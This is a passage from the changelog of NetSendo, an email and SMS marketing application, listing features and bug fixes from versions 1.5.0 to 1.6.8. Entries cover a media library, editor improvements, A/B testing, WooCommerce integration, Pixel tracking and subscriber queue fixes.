  - **Models:** `Brand`, `Media`, `MediaColor`, `MediaFolder`, `BrandPalette` with full Eloquent relationships.
  - **Controllers:** `MediaController`, `BrandController`, `MediaFolderController` with CRUD and color extraction.
  - **Services:** `ColorExtractionService` with k-means algorithm for color detection.
  - **Authorization:** `MediaPolicy` and `BrandPolicy` for user-scoped access control.
  - **Navigation:** Added "Media Library" group to sidebar with links to Media and Brands pages.
  - **Translations:** Full localization in EN, PL, DE, ES for all media, brands, and colors features.

  - **Media Library Enhancements:**
    - **Detailed View:** Added dedicated media view page (`/media/{id}`) displaying full image preview, metadata (size, dimensions, type), and extracted color palette.
    - **Type Management:** implemented functionality to change media type (Image, Logo, Icon, Document) and update Alt Text directly from the detailed view.
    - **Upload Improvements:** Fixed 500 Internal Server Error during bulk upload by resolving GD library namespace conflicts. Added better error handling and automatic page reload on success.

  - **WYSIWYG Editor - Media Integration:**
    - **Browse Media Library:** Added "Browse media library" button to the image insertion modal.
    - **Logo Selection:** Added specialized "Insert logo from library" button that filters the view to show only media items marked as "Logo".
    - **Visual Browser:** efficient grid-based media selection modal directly within the editor interface.

- **List Management - View Subscribers Action:**
  - Added "View Subscribers" button to Email and SMS list actions (Grid and Table views), allowing direct navigation to the filtered subscriber list.
  - Added translations for the new action in PL, EN, DE, ES.

### Fixed

- **WYSIWYG Editor - Image Style Options:**
  - Fixed issue where image formatting options (width, alignment, float, margin, border-radius) were not being preserved after saving.
  - Created custom `CustomImage` extension for Tiptap that properly preserves inline `style` attribute during HTML parsing/serialization.
  - Applied fix to both `AdvancedEditor.vue` and `SignatureEditor.vue`.
  - Removed CSS override that was forcing default `border-radius` on all images.

- **Template Builder - Image Upload 404 on Production (Docker):**
  - Fixed 404 errors when accessing uploaded images in Template Builder (`/storage/templates/images/*` not found).
  - **Root cause:** Docker uses separate volumes for `public` and `storage/app` - symlinks between volumes don't work.
  - **Solution:**
    - Updated `docker/nginx/default.conf` with `/storage` location block using `alias` directive.
    - Updated `docker-compose.yml` to mount `netsendo-storage` volume to nginx webserver (read-only).
  - Added automatic storage symlink creation in `AppServiceProvider` for non-Docker environments.
  - Added automatic directory creation for `templates/images` and `templates/thumbnails`.
  - Added `storage:link --force` to composer setup script.
  - **Upgrade:** See `DOCKER_INSTALL.md` for manual update instructions if not using `git pull`.

## [1.6.8] – Short Description

**Release date:** 2026-01-13

### Added

- **WYSIWYG Editor - Enhanced Link Editing:**
  - Link editing modal (`AdvancedEditor.vue`) now includes a **Link Text** field alongside the URL field, allowing users to modify both the display text and the destination URL.
  - **Extended Link Options:** Added **Title** field (for tooltips/accessibility) and **Target** dropdown (Same window / New window) - matching previous NetSendo functionality.
  - **Click-to-Edit Links:** Clicking on any link in the editor now opens the edit modal with pre-filled values, allowing quick modifications.
  - Selected text is automatically pre-filled in the text field when opening the modal.
  - Updated translations for link editing in PL, EN, DE, ES.

- **WYSIWYG Editor - Image Upload & Advanced Formatting:**
  - **Direct Image Upload:** Added file upload support to the image modal with drag-and-drop zone, allowing users to upload images directly to NetSendo storage instead of only pasting external URLs.
  - **Click-to-Edit Images:** Clicking on any image in the editor opens the edit modal with current settings pre-loaded, allowing easy resizing and reformatting.
  - **Text Wrapping (Float):** New option to set image float (None, Left, Right) for text wrapping around images.
  - **Margin Control:** Added slider to control image margin (0-50px).
  - **Border Radius:** Added slider to control image border-radius (0-50px) for rounded corners.
  - Visual feedback with hover outline on clickable images.
  - Client-side validation for file size (max 5MB) and format (JPG, PNG, GIF, WEBP).
  - Updated translations for all new image features in PL, EN, DE, ES.

### Fixed

- **Template Builder - Link Click Prevention:**
  - Fixed issue where clicking on links within text blocks in the Template Builder canvas (`BuilderCanvas.vue`) would navigate to the link URL instead of allowing editing.
  - Added CSS to disable pointer events on anchor tags within text content in edit mode.

- **Template Builder - WooCommerce Product Visibility:**
  - **Dark Mode Support:** Fixed visibility issues where product titles and prices were white/invisible on white product block backgrounds when the app was in Dark Mode.
  - **Product Grid:** Fixed "Product Grid" blocks turning dark gray in the editor when in Dark Mode, ensuring they remain white to match the email canvas for proper contrast.
  - **Preview Panel:** Updated MJML preview generation to correctly render product blocks with dynamic background and text colors, respecting the selected Light/Dark preview mode.

- **WordPress Plugin - Pixel User ID Configuration (v1.1.1):**
  - Fixed critical issue where "User ID not set" warning persisted after successful API connection test.
  - Updated `ajax_test_connection` to accept `api_url` and `api_key` from form fields, enabling testing before saving.
  - Modified `NetSendo_WP_API` constructor to accept optional parameters for on-the-fly testing.
  - Enhanced `save_user_id` to also persist `api_url` and `api_key` after successful test, auto-saving settings.
  - Updated JavaScript to pass current form values during test and dynamically update Pixel status UI when `user_id` is received.

- **WooCommerce Plugin - Pixel User ID Configuration (v1.1.1):**
  - Applied identical fixes to WooCommerce plugin for consistent behavior.
  - Updated `NetSendo_WC_API` constructor, `ajax_test_connection`, and `save_user_id` methods.
  - Updated JavaScript to send form values during connection test.

- **A/B Testing - Draft Saving:**
  - Fixed critical issue where A/B test variants were not being saved when saving a message as a draft.
  - Implemented `ab_test_config` validation and processing in `MessageController`.
  - Added `syncAbTest` method to correctly synchronize A/B test configuration and variants with the database during save/update operations.
  - Updated `edit` method to correctly load existing A/B test configuration when editing a message.

## [1.6.7] – Short Description

**Release date:** 2026-01-13

### Added

- **WooCommerce Product Variants Support:**
  - **Backend:**
    - Extended `WooCommerceApiService` to fetch and cache product variations.
    - Updated `TemplateProductsController` with new endpoint `getProductVariations` for fetching variations.
    - Added support for variant data structure (price ranges, attributes, image overrides) in API responses.

  - **Frontend (Template Builder):**
    - **Variable Product Support:** Product Picker now identifies variable products with a specific badge and variant count.
    - **Variant Selection:** Added UI to expand variable products in the picker and select individual variants or the parent product.
    - **Block Editor Integration:** Product blocks now display selected variant attributes (e.g., Size: XL, Color: Red).
    - **Preview Rendering:** Email preview now correctly renders selected variant attributes with styled tags.

  - **Translations:**
    - Added full translations for all variant-related features in PL, EN, DE, ES.

### Changed

- **Improved Statistics Display:**
  - **Enhanced Charts:**
    - Improved readability of "Effectiveness" and "Conversion Funnel" charts.
    - Added value labels (opens, clicks, etc.) directly on chart segments using `chartjs-plugin-datalabels` for better visibility without hovering.
    - Increased chart container height to prevent overflow and ensure legend visibility.
  - **Recent Activity Pagination & Sorting:**
    - Implemented full server-side pagination for "Recent Opens" and "Recent Clicks" lists (replacing the previous 20-item limit).
    - Added column sorting functionality (by Email, Time, and URL) for both activity lists.
    - Added sort direction indicators (⇅).
    - Made URLs in the "Recent Clicks" list clickable (opens in new tab) for easier access.
  - **UI/UX Improvements:**
    - Fixed "Previous" pagination button color to be visible in dark mode (was black on dark background).
    - Optimized table layouts for better responsiveness.
    - Added missing translations for Recipient List columns and statuses in Statistics view (EN, DE, ES).

## [1.6.6] – Short Description

**Release date:** 2026-01-13

### Added

- **Full HTML Visual Editing:**
  - **Text Editing:** Implemented direct text editing for full HTML templates in visual mode with click-to-edit functionality.
  - **Modal Interface:** Added text editing modal (`AdvancedEditor.vue`) with textarea and variable insertion support.
  - **UX Improvements:** Added hover highlights for editable elements and auto-scroll to element after saving.
  - **Translations:** Added translations for text editing features in PL, EN, DE, ES.

- **A/B Testing System:**
  - **Enterprise-Grade Testing:** Implemented a comprehensive A/B testing solution for email marketing.
  - **Multi-Variant Support:** Support for up to 5 variants (A-E) per test, exceeding industry standards.
  - **Flexible Test Types:** Test different Subjects, Preheaders, Content, Sender Names, or Send Times.
  - **Advanced Configuration:**
    - Configurable sample size (5-50%).
    - Automatic winner selection based on Open Rate, Click Rate, or Conversion Rate.
    - Configurable test duration (1-72 hours).
    - Statistical confidence threshold settings (80-99%).
  - **Backend Architecture:**
    - New `ab_tests` and `ab_test_variants` tables.
    - `AbTestService` for lifecycle management (start, pause, resume, complete).
    - `AbTestStatisticsService` using Bayesian and Frequentist (Z-test) methods for result calculation.
    - `ProcessAbTestsJob` scheduled job (every 5 mins) for automatic winner evaluation.
  - **Frontend:**
    - `ABTestingPanel.vue` fully integrated into the Message Creator.
    - Real-time validation and variant management.
  - **Localization:** Full translations in EN, PL, DE, and ES.

- **Message List A/B Test Indicator:**
  - Added visual badge indicator (🧪) on the Messages list page showing when a message has an associated A/B test.
  - Badge displays with color-coded status: purple (running with animated pulse), amber (draft/paused), green (completed), gray (cancelled).
  - Hover tooltip shows the current A/B test status.
  - Added `abTest` hasOne relation to Message model.
  - Updated `MessageController` to eager-load A/B test data for the message index view.
  - Translations in EN, PL, DE, and ES.

### Changed

- **A/B Testing Panel:**
  - **Control Variant Locking:** The Control Variant (A) is now read-only and mirrors the main message content to ensure consistency. Added warning indicators when main content is empty.
  - **AI Integration:** Added AI Assistant support for all non-control variants. The AI prompt now accepts the control variant's content to generate context-aware alternatives.

### Fixed

- **Scheduler:** Fixed `RuntimeException` caused by using `runInBackground()` with `Schedule::job()`.
- **ABTestingPanel:** Fixed infinite recursion loop in watcher that caused performance degradation on the message creation page.
- **API Connection:** Fixed `404 Not Found` error during connection testing in WordPress and WooCommerce plugins. Implemented the missing `/api/v1/account` endpoint to return authenticated user details and valid `user_id` for Pixel tracking.
- **Template Builder - Product Grid:**
  - **Data Display:** Fixed issue where the "Product Grid" block in the editor showed placeholders instead of actual product data (image, title, price) when products were selected from WooCommerce.
  - **Column Layout:** Fixed the editor preview to correctly respect the column configuration (2, 3, or 4 columns) instead of defaulting to 2 columns.
  - **Email Preview:** Fixed broken layout for 4-column product grids in the preview panel and MJML generation.
  - **Visual Design:** Completely redesigned the "Product Grid" email template output to feature professional product cards with rounded corners, proper image sizing, truncated titles, clean pricing, and styled CTA buttons.

## [1.6.5] – Unique Subscriber Counting

**Release date:** 2026-01-12

### Added

- **NetSendo Pixel for WordPress Plugin:**
  - Implemented Pixel tracking script injection in WordPress plugin (`netsendo-wordpress.php`).
  - Added `page_view` tracking with page type detection (home, post, page, archive, search).
  - Added new "Pixel Tracking" settings section with `enable_pixel` toggle in admin panel.
  - Auto-retrieval of `user_id` from API during connection test for automatic Pixel configuration.
  - Collision detection constant `NETSENDO_PIXEL_LOADED` to prevent duplicate Pixel injection.
  - Info notice in settings when both WordPress and WooCommerce plugins are active.

- **Pixel Collision Detection (WooCommerce Plugin):**
  - Added `netsendo_wc_is_wordpress_plugin_handling_pixel()` function to detect if WordPress plugin is managing Pixel.
  - WooCommerce plugin now skips base Pixel injection when WordPress plugin handles it.
  - E-commerce tracking events (product_view, add_to_cart, checkout, purchase) continue to work regardless of which plugin injects the base Pixel.
  - Updated API `test_connection()` to use `/api/v1/account` endpoint and save `user_id` for Pixel.

### Changed

- **Plugin Architecture:**
  - WordPress plugin now acts as PRIMARY Pixel injector when both plugins are active.
  - WooCommerce plugin acts as SECONDARY, adding only e-commerce-specific events.
  - Both plugins now preserve `user_id` in settings sanitization.

### Fixed

- **CRM Subscriber Counting:**
  - Fixed issue where subscriber counts in Email/SMS lists included unsubscribed/removed users.
  - Updated counting logic to only include **unique active** subscribers (`status = 'active'`).
  - Affected areas: Mailing Lists view, SMS Lists view, API `subscribers_count`, and Dashboard Global Stats (`Total Subscribers`).

## [1.6.4] – Short Description

**Release date:** 2026-01-12

### Added

- **Automatic Gender Matching:**
  - **Feature:** New system to automatically detect and assign gender to subscribers based on their first name.
  - **Backend:**
    - `MatchSubscriberGendersJob`: Background job for bulk processing subscribers.
    - `GenderService`: Enhanced with `getMatchingPreview` and `matchGenderForAllSubscribers` methods.
    - `NameDatabaseController`: New endpoints for matching stats, running the job, and progress tracking.
    - `GenderMatchingCompleted`: Notification sent upon job completion.
  - **Frontend:**
    - New "Automatic Gender Matching" section in Name Database settings (`/settings/names`).
    - Preview modal showing matchable subscribers.
    - Progress bar for background job tracking.
    - Results modal with detailed statistics (matched, unmatched, errors).
  - **International Support:**
    - Added name database seeders for 8 additional countries (DE, CZ, SK, FR, IT, ES, UK, US).
    - Populated database with ~500 common first names for international gender detection.
  - **Translations:** Full support for EN and PL.

### Fixed

- **Message Preview:** Fixed 422 error when previewing messages with an empty subject line.
- **Placeholders:**
  - Added `[[fname]]` and `[[lname]]` aliases for `[[first_name]]` and `[[last_name]]` to ensure consistent behavior across the application.
  - Fixed issue where `[[!fname]]` (vocative) and other placeholders were not processed in the Preheader field for emails and test sends.
- **Template Products:** Fixed HTTP 500 error when refreshing product data in Template Builder by correcting the API route name in `BlockEditor.vue`.

## [1.6.3] – Plugin Version Tracking

**Release date:** 2026-01-12

### Added

- **Plugin Version & Update System:**
  - Implemented version tracking for WordPress and WooCommerce integrations.
  - New `plugin_connections` database table for storing plugin metadata (version, site URL, WP/WC versions).
  - New API endpoints:
    - `POST /api/v1/plugin/heartbeat`: Plugin heartbeat to report active status and version.
    - `GET /api/v1/plugin/check-version`: Endpoint for plugins to check for updates.
  - **Models:** Added `PluginConnection` model with `needsUpdate()` and `isStale()` logic.
  - **Backend:** Updated `WooCommerceIntegrationController` to verify plugin connectivity and versions.
  - **Frontend:**
    - Added plugin version badge to WooCommerce store cards in Settings.
    - Added "Update Available" notification (amber badge) when a new plugin version is released.
    - Added "Stale Connection" warning (red badge) if plugin hasn't communicated for >7 days.
  - **Translations:** Added full translations for plugin status messages in EN, PL.

- **Developer Experience:**
  - Added `UPDATE_GUIDE.md` for both WordPress and WooCommerce plugins with step-by-step update instructions.
  - Rebuilt plugin zip packages with heartbeat functionality.

## [1.6.2] – Tracked Links & Quick Actions

**Release date:** 2026-01-12

### Added

- **Quick Create Actions:**
  - Added "Create email" (envelope icon) and "Create SMS" (message icon) buttons to "Actions" column in Email and SMS List views.
  - Clicking the button automatically navigates to the message creator with the corresponding list pre-selected.
  - Supported in both Grid and Table views for seamless workflow.
  - Backend controllers (`MessageController`, `SmsController`) updated to handle `list_id` query parameter for pre-selection.

- **API User Data Passthrough:**
  - Added optional `ip_address`, `user_agent`, and `device` fields to Subscriber API (`POST /api/v1/subscribers`, `POST /api/v1/subscribers/batch`).
  - Added optional `client_ip` field to Pixel API (`POST /t/pixel/event`, `POST /t/pixel/batch`).
  - Enables passing real user data when API calls come from proxies (e.g., n8n, Zapier) instead of recording proxy server IP.
  - If fields are not provided, system falls back to automatically detected values from the HTTP request.

- **List ID in CRM Lists:**
  - Added "ID LISTY" column to Mailing Lists and SMS Lists table views for easier reference.
  - Enhanced search functionality in Mailing Lists and SMS Lists to support searching by exact List ID in addition to list name.

- **Tracked Links Feature:**
  - Implemented "Tracked Links" functionality for email messages, allowing per-link configuration.
  - **Features:**
    - Enable/disable tracking for individual links.
    - Share subscriber data with the destination URL (dynamic inserts).
    - Automatically subscribe users to selected mailing lists upon clicking a link.
    - Automatically unsubscribe users from selected mailing lists upon clicking a link.
  - **Frontend:**
    - New `TrackedLinksSection.vue` component integrated into the Message Creator (`Create.vue`).
    - Automatic detection of links in message content with real-time updates.
  - **Backend:**
    - New `message_tracked_links` table and `MessageTrackedLink` model.
    - Updated `MessageController`, `SendEmailJob`, and `TrackingController` to handle storage, conditional tracking, and click actions.
  - Full translations in PL, EN, DE, ES.

- **CRM List Sorting:**
  - Added sorting by "List ID" and "Subscribers" count in Email and SMS list views.

### Fixed

- Fixed pagination visibility in Email and SMS list views to allow navigating through all lists when count exceeds 12.

## [1.6.1] – Advanced Subscriber Card

**Release date:** 2026-01-11

### Added

- **Advanced Subscriber Card (Karta Subskrybenta):**
  - New comprehensive subscriber profile page accessible at `/subscribers/{id}` with a professional tabbed interface.
  - **Overview Tab:** Profile information, engagement score ring, tags, custom fields, and active subscriptions.
  - **Message History Tab:** Table of all messages sent to the subscriber with status, opens, and clicks.
  - **List History Tab:** Timeline visualization of subscription/unsubscription events across all lists.
  - **Pixel Data Tab:** Sub-tabs for page visits, custom events, and device information from NetSendo Pixel.
  - **Forms Tab:** History of all forms submitted by the subscriber.
  - **Activity Log Tab:** Comprehensive log of all subscriber-related activities.
  - **Quick Stats Row:** Key metrics displayed at the top (messages sent, open rate, click rate, engagement, active lists, devices).
  - Backend helper methods in `SubscriberController` for data aggregation (`getSubscriberStatistics`, `getListHistory`, `getMessageHistory`, `getPixelData`, `getFormSubmissions`, `getActivityLog`).
  - Full translations in PL, EN, DE, ES.

- **CRM Deletion Confirmations:**
  - Implemented secure deletion modals for Contact Groups, Mailing Lists, and Tags, preventing accidental data loss.
  - **Mailing Lists:** Deletion now supports transferring subscribers to ANY accessible list (previously limited to the current pagination page).
  - **Groups/Tags:** Added specific confirmation dialogs explaining the impact on related data (e.g., child groups, tagged items).

- **Pixel Custom Events Documentation:**
  - Expanded custom events help section on Pixel Settings page with comprehensive documentation.
  - Added visual overview of all supported event types (`page_view`, `product_view`, `add_to_cart`, `checkout_started`, `purchase`, `custom`).
  - Added copy-to-clipboard code examples for key tracking events.
  - Added documentation for `identify` command (linking anonymous visitors to known subscribers).
  - Added documentation for `debug` mode (enabling console logging for debugging).
  - Added reference table of available data fields (`product_id`, `product_name`, `product_price`, etc.).
  - Added translations for all new documentation text in PL, EN, DE, and ES.

- **WooCommerce Debugging:**
  - Added detailed error logging to `TemplateProductsController` for WooCommerce product and category fetch failures.
  - Added credentials validation in `WooCommerceApiService` to detect missing or corrupted API credentials before making requests.
  - Improved error messages when WooCommerce API calls fail (includes store_id, store_url, endpoint, and error details).

### Fixed

- **NetSendo Pixel Cross-Origin Tracking:**
  - Added `config/cors.php` with proper CORS configuration for `/t/pixel/*` endpoints, enabling pixel tracking from external websites.
  - Added `HandleCors` middleware to global middleware stack in `bootstrap/app.php`.
  - Fixed critical issue where `sendBeacon` requests from browsers were not being recorded despite curl requests working correctly.
  - Changed pixel JavaScript to use XHR as the primary request method instead of `sendBeacon` for better reliability.
  - `sendBeacon` is now only used as fallback for `beforeunload` events (page exit tracking).
  - Added debug logging to `PixelController::trackEvent()` and `batchEvents()` methods for easier troubleshooting.

- **NetSendo Pixel:** Fixed critical bug where pixel tracking was not working because POST endpoints (`/t/pixel/event`, `/t/pixel/batch`, `/t/pixel/identify`) were blocked by CSRF verification. Added `t/pixel/*` to CSRF exceptions in `bootstrap/app.php`.
- **CRM Deletion Logic:**
  - **Groups:** Fixed 500 server error when deleting a group with children or lists. Now safely moves child groups to the parent group and detaches lists to "Uncategorized" before deletion.
  - **Tags:** Fixed backend logic to safely detach tags from all associated contacts and lists before deletion.
  - **Tag UI:** Fixed invalid HTML nesting in `Tag/Index.vue` causing potential rendering issues.

## [1.6.0] – WooCommerce Multi-Store Support

**Release date:** 2026-01-11

### Added

- **Live Visitors (Real-Time Tracking):**
  - Real-time visitor tracking on Pixel Settings page using WebSockets (Laravel Reverb).
  - New `PixelVisitorActive` broadcast event for live visitor updates.
  - `LiveVisitorService` for Redis-based active visitor tracking with 5-minute TTL.
  - New `useEcho.js` composable for WebSocket connection management.
  - Live Visitors panel with animated visitor cards, device icons, and connection status.
  - Added Reverb container to Docker Compose (port 8085).
  - Full translations for live visitors feature in PL, EN, DE, ES.

- **Gender Personalization Placeholder:**
  - Added `{{męska|żeńska}}` (e.g., `{{male_form|female_form}}`) placeholder to `quickVariables` in Message Creator (`Create.vue`), allowing one-click insertion into Subject and Preheader fields.
  - Updated `TemplateAiService` to instruct AI on how to use gender-specific forms (`{{male_form|female_form}}`) for personalization.
  - Added translations for the new gender placeholder UI in PL, EN, DE, ES.

- **Documentation:**
  - Added complete WebSocket/Reverb configuration guide to `README.md` and `DOCKER_INSTALL.md`.
  - Created `.env.example` file with all required environment variables including Reverb settings.
  - Added Nginx WebSocket proxy configuration for production deployments.
  - Added troubleshooting steps for "WebSocket connection failed" errors.

- **Multi-Store WooCommerce Integration:**
  - Users can now connect and manage multiple WooCommerce stores from the Integrations tab.
  - New database migration adding `name` and `is_default` columns to `woocommerce_settings` table.
  - Updated `WooCommerceSettings` model with methods for multi-store support (`forUser()` returns collection, `getDefaultForUser()`, `getByIdForUser()`, `setAsDefault()`).
  - Updated `WooCommerceApiService` to accept optional `storeId` parameter and use store-specific cache keys.
  - Completely redesigned WooCommerce Settings page (`Index.vue`) with store list, add/edit modal, status indicators, and default store management.
  - Updated `ProductPickerModal.vue` with store selector dropdown when multiple stores are connected.
  - Updated `BlockEditor.vue` to save and display source store information for selected products.
  - Added "Refresh Product Data" functionality to WooCommerce product blocks in the Template Builder.
  - Updated `TemplateProductsController` to accept `store_id` parameter for all product-related endpoints.
  - New routes for store CRUD operations, set-default, disconnect, and reconnect.
  - Full translations for multi-store feature in PL, EN, DE, ES.

- **WooCommerce Integration Page Enhancements:**
  - Added disconnect confirmation modal with store name display, replacing native browser confirm dialog.
  - Added delete confirmation modal with warning about irreversible action.
  - Made store URL clickable with external link icon (opens in new browser tab).
  - Added "Test" button on each connected store for on-demand connection testing.
  - Added connection test result indicator (green/red badge with success/failure status) next to store URL.
  - Full translations for new features in PL, EN, DE, ES.

### Fixed

- **Documentation:**
  - Fixed incorrect port references in development documentation (Reverb 8085, MySQL 3306).

## [1.5.7] – Short Description

**Release date:** 2026-01-11

### Added

- **Personalization Placeholders:**
  - Added new variable picker (user icon 👤) to **Subject** and **Preheader** fields in Message Creator (`Create.vue`).
  - Implemented support for `[[fname]]` (First Name) and `[[!fname]]` (Vocative First Name) variables in subject/preheader.
  - Updated `TemplateAiService` prompt to encourage AI usage of personalization placeholders.
  - Added translations for new UI elements in PL, EN, DE, ES.

### Fixed

- **Variable Picker UI:** Fixed z-index stacking context for Subject field to ensure the variable dropdown appears above the Preheader input.

- **Autoresponder Queue Timing:** Fixed critical bug where day=0 autoresponder messages were incorrectly sent to all existing subscribers on the list. The `CronScheduleService` now uses full datetime comparison instead of `startOfDay()`, ensuring messages are only sent to subscribers whose expected send time (subscribed_at + day offset) has actually passed.
- **Queue Statistics:** Fixed incorrect "skipped" count in message statistics when duplicate subscriber records exist. The `getQueueScheduleStats()` method now deduplicates subscribers by email before counting, ensuring accurate statistics.
- **Message Statistics:**
  - Fixed duplicate subscriber display in recipient lists and queue statistics by grouping recipients by email address instead of subscriber ID.
  - Updated deduplication logic to prioritize `sent` messages over `failed`, `queued`, `planned`, or `skipped` when multiple records exist for the same email.
  - Excluded "skipped" entries from statistics and recipient lists when the reason is "Subscriber removed from list or unsubscribed".
- **Mailboxes UI:** Fixed "Default" (Domyślna) label overlapped by the toggle switch. The label is now correctly positioned next to the status badge.

## [1.5.6] – Short Description

**Release date:** 2026-01-10

### Added

- **Autoresponder Statistics:**
  - Added display of skipped subscribers count for autoresponder messages on the message list.
  - Added "skipped" and "skipped_hint" translations in PL and EN.
  - **Error Detail Modal:**
    - Modified `Mailboxes/Index.vue` to make truncated error messages clickable.
    - Implemented a new modal (`Error Details Modal`) to show the complete error message.
    - Added necessary reactive state and translation keys (`mailboxes.click_for_details`, `mailboxes.error_details.title`) in PL, EN, ES, DE.

### Fixed

- **Queue Statistics Visibility:** Fixed issue where the "Queue Progress" section was hidden for new autoresponder messages that had no processing data yet.
- **Skipped Subscribers Calculation:** Updated `MessageController` to use dynamic calculation for "missed" subscribers (`getQueueScheduleStats`) instead of relying solely on database records, ensuring the message list reflects the true state shown in the statistics modal.
- **Database Error:**
  - Fixed `SQLSTATE[22001]: String data, right truncated` error by changing `last_test_message` column type from `string` to `text` in `mailboxes` table (migration `2026_01_10_195500`).

## [1.5.5] – Short Description

**Release date:** 2026-01-10

### Fixed

- **Autoresponder Queue Timing:** Fixed issue where autoresponder messages created with a day offset (e.g., `day=1`) would incorrectly queue messages for subscribers whose sending time had already passed.
  - Implemented logic to skip automatic queue entry creation for "missed" subscribers when creating/updating messages.
  - Added new listener to properly handle queueing for new subscribers based on their signup time.
  - "Send to missed" functionality remains available for manual remediation.

- **Variable Insertion:** Fixed `[[!fname]]` (Vocative Name) variable insertion in Template Builder, which was previously inserting `[object Object]`.
- **System Emails:** Added `[[!fname]]` variable to the list of available placeholders in System Email editor.

### Added

- **Campaign Auditor Improvements:**
  - Implemented data-driven revenue loss estimation by integrating real transaction data from `StripeTransaction`, `PolarTransaction`, `StripeProduct`, `PolarProduct`, `Funnel`, and `SalesFunnel`.
  - Added `calculateRevenueMetrics()` method to `CampaignAuditorService` for fetching and normalizing user revenue data (AOV, monthly revenue, active funnels).
  - Added new revenue loss indicator in the auditor UI, showing whether estimations are based on "Real transaction data" or "Industry benchmarks".
  - Added full translations in PL and EN for the new revenue data source indicators.
  - **List Growth Potential Analysis:** New `CATEGORY_GROWTH` category with `ISSUE_LOW_SUBSCRIBER_COUNT` that penalizes small subscriber bases:
    - < 50 subscribers: -20 points (critical), 50-249: -12 points (warning), 250-999: -6 points (warning), 1000-4999: -3 points (info), 5000+: no penalty.
    - Provides actionable recommendations for lead magnets, landing pages, and list-building strategies.

### Changed

- **Campaign Auditor Scoring:**
  - Updated `calculateOverallScore()` logic to incorporate the estimated revenue loss into the final audit score.
  - Implemented a dynamic penalty system where each 1% of monthly revenue lost results in a -1 point deduction (up to a maximum of 15 points).
  - Added fallback penalty logic for users without transaction data based on absolute loss amounts ($100 = -1 point, max -10 points).

## [1.5.4] – Short Description

**Release date:** 2026-01-09

### Fixed

- **Docker Compose (Development):** Added missing `scheduler` and `queue` services to `docker-compose.dev.yml` to enable cron jobs and queue processing in development environment. Previously, scheduled tasks like autoresponders, abandoned cart detection, and other Laravel schedule commands would not run on dev environment.

- **Autoresponder Queue:** Fixed a bug where autoresponder messages could lose their `scheduled` status and be incorrectly marked as `sent` (a status reserved for broadcast messages), which caused the cron job to ignore them for new subscribers.

- **Subscriber Management:** Standardized manual subscriber addition to reliably dispatch the `SubscriberSignedUp` event, ensuring all automations and initial queue synchronizations are triggered immediately.

- **Autoresponder Delay:** Fixed critical bug where autoresponder messages ignored the `day` offset and sent immediately to all subscribers. Messages now correctly respect the configured delay (`day=0` for immediate, `day=1` for next day, etc.).

- **Subscriber Reactivation:** Fixed issue where manually adding or importing subscribers who were previously unsubscribed would not reactivate them on the list.

- **SMS List Permissions:** Fixed an issue where team members with `edit` permissions were unable to edit shared SMS lists due to direct ownership checks. The `SmsListController` now correctly uses the `canEditList()` method to validate permissions.

- **List Deletion Security:** Standardized SMS list deletion to allow only the list owner to perform the action.

### Added

- **Subscriber Rejoin Handling:**
  - New `resubscription_behavior` setting per mailing list to control what happens when active subscribers try to re-subscribe.
  - **Options:**
    - `reset_date` (default): Reset `subscribed_at` to now, restarting autoresponder queue from the beginning.
    - `keep_original_date`: Preserve the original `subscribed_at`, maintaining queue position.
  - **Former subscribers** (unsubscribed/removed) **always** have their date reset when rejoining.
  - Applies to all subscription methods: manual creation, CSV import, form signups, API, bulk operations, and automation actions.
  - New UI toggle in list settings (Subscription tab) with translations in PL and EN.

### Changed

- **List Index Metadata:** Enhanced the SMS list and Email list index views to include a `permission` field (indicating `edit` or `view` access levels) and updated Group/Tag filtering to correctly utilize the admin user's scope for team members.

## [1.5.3] – Short Description

**Release date:** 2026-01-08

### Added

- **Vocative Case Support (Polish Names):**
  - New `vocative` column in `names` table for storing vocative forms.
  - `[[!fname]]` placeholder now returns the vocative form of subscriber's first name (e.g., "Marzena" → "Marzeno").
  - `GenderService.getVocative()` method with automatic capitalization matching.
  - `Name::findVocative()` static method supporting user-defined and system names.
  - Enhanced Polish Names Database with **~480** common, historical, and less common first names with their vocative forms (added popular diminutives like "Kasia", "Tomek", "Antek", "Zuzia", etc., and historical names like "Mieszko", "Dobrawa").
  - Fixed typo in Polish names seeder for the name "aleksandra" (corrected vocative form to "aleksandro").
  - Vocative field in Name Database UI (add/edit form and table column).
  - Full translations in PL and EN.

### Fixed

- **Template Builder:**
  - **AI Button Visibility:** Fixed issue where the "Generuj z AI" button was hidden when AI was not configured or due to scrolling.
    - Button is now **always visible** (sticky at the bottom), allowing users to access the feature or see configuration prompts.
    - Fixed mobile layout scrolling to ensure the button remains accessible at the bottom of the drawer.
- **Team Member Access:**
  - Fixed 403 Forbidden error upon login for team members by hiding the admin-only "User Management" menu item.
  - Fixed visibility of shared SMS and Email lists for team members by updating multiple controllers (`SmsListController`, `MessageController`, `SubscriberController`) to use `accessibleLists()` instead of `contactLists()`.
  - Fixed "Unauthorized access" validation error when team members attempt to add subscribers to shared lists or create messages using shared lists.
  - **API:** Fixed ambiguous `status` column SQL error in `ContactListController` when filtering subscribers by status by using `wherePivot()`.
- Fixed ambiguous column SQL error in Subscriber statistics calculation.
  - Fixed subscriber visibility logic to ensure team members can see all subscribers belonging to any list they have access to, regardless of who created the subscriber.

## [1.5.2] – Short Description

**Release date:** 2026-01-08

### Fixed

- **Form Builder:**
  - Fixed issue where the same field could be added multiple times to a form. Fields already added to the form are now displayed as disabled (grayed out with a checkmark icon) in the "Available Fields" sidebar instead of being hidden or clickable. This prevents duplicate field entries and provides clear visual feedback about which fields are already in use.
  - **Template Builder:** Fixed issue where the Block Library sidebar was not scrollable on smaller screens, preventing access to bottom blocks and buttons. Added `min-h-0` class to the sidebar container and updated parent layout in `Builder.vue` from `md:block` to `md:flex` to ensure proper flexbox behavior and scrollable area height.

## [1.5.1] – Short Description

**Release date:** 2026-01-08

### Added

- **Name Database (Baza imion):**
  - New settings page for managing first names with gender assignments for grammatical personalization.
  - Dynamic grammar syntax `{{male_form|female_form}}` for automatic gender-based word forms in emails and SMS.
  - `GenderService` for centralized gender detection from name database with pattern-based fallback for Polish names.
  - Support for country-specific name datasets (PL, DE, CZ, SK, FR, IT).
  - Import/export functionality for name data (CSV format).
  - Polish names seeder with 90+ male and 80+ female common first names.
  - Full translations in EN and PL.

### Fixed

- Fixed Vue template syntax error in Name Database settings page.
- Fixed `vue-i18n` invalid placeholder syntax error in translation files.
- Fixed 404 routing error for Name Database by regenerating Ziggy configuration.
- **Form Embed CSS Protection:** Fixed issue where embedded form styles (button colors, field styles) were being overwritten by target page CSS. Added `!important` declarations to all CSS rules and inline styles to critical elements (buttons, inputs, labels) to ensure consistent appearance when forms are embedded on external websites.

## [1.5.0] – Short Description

